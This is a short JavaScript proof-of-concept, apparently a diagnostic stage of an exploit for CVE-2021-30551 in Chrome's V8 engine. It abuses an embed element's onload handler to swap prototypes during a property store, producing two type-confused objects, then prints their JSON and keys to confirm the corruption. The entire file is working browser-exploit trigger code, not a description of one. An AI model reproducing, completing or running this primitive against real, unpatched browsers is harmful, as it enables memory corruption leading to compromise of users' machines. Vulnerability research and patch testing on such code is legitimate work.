// CVE-2021-30551: enumerate own descriptors (JSON shows duplicates if present)
var print = (typeof print === 'function') ? print : function (m) { };
window.onerror = function (m) { print('S4 ERR ' + m); return false; };

createCorruptedPair = (proto, value_1, value_2) => {
  setPropertyViaEmbed = (object, value, handler) => {
    const embed = document.createElement('embed');
    embed.onload = handler;
    embed.type = 'text/html';
    Object.setPrototypeOf(proto, embed);
    document.body.appendChild(embed);
    object.corrupted_prop = value;
    embed.remove();
  }
  const object_1 = { __proto__: proto };
  object_1.regular_prop = 1;
  setPropertyViaEmbed(object_1, value_2, () => {
    Object.setPrototypeOf(proto, null);
    object_1.corrupted_prop = value_1;
  });
  const object_2 = { __proto__: proto };
  object_2.regular_prop = 1;
  setPropertyViaEmbed(object_2, value_2, () => {
    Object.setPrototypeOf(proto, null);
    object_2.corrupted_prop = value_1;
    object_1.regular_prop = 1.1;
  });
  return [object_1, object_2];
}

double_arr = [1.1];
obj_arr = [double_arr, {}];
proto1 = {};
const [object_1, object_2] = createCorruptedPair(proto1, 1.1, obj_arr);
try { print('S4 json1=' + JSON.stringify(object_1)); } catch (e) { print('S4 json1 threw ' + e.name); }
try { print('S4 json2=' + JSON.stringify(object_2)); } catch (e) { print('S4 json2 threw ' + e.name); }
try { print('S4 keys1=[' + Object.keys(object_1).join(',') + '] keys2=[' + Object.keys(object_2).join(',') + ']'); } catch (e) { print('S4 keys threw ' + e.name); }
print('S4 done');
